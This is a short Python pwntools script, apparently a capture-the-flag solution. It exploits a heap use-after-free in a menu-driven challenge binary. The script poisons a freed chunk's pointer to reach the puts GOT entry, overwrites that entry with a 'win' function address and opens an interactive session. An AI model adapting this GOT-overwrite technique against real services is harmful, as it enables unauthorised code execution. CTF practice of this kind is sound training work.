from pwn import *

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'chal.sieberr.live', 21004
r = remote(HOST, PORT)

win = 0x400817
puts_got = 0x601020

def add_chunk(index):
    r.sendlineafter('> ', '1')
    r.sendlineafter('> ', str(index))

def free_chunk(index):
    r.sendlineafter('> ', '2')
    r.sendlineafter('> ', str(index))
    
def write_chunk(index, data):
    r.sendlineafter('> ', '3')
    r.sendlineafter('> ', str(index))
    r.sendlineafter('> ', data)

add_chunk(0)
add_chunk(1)
free_chunk(0)
write_chunk(0, p64(puts_got))
add_chunk(2)
add_chunk(3)
write_chunk(3, p64(win))
r.interactive()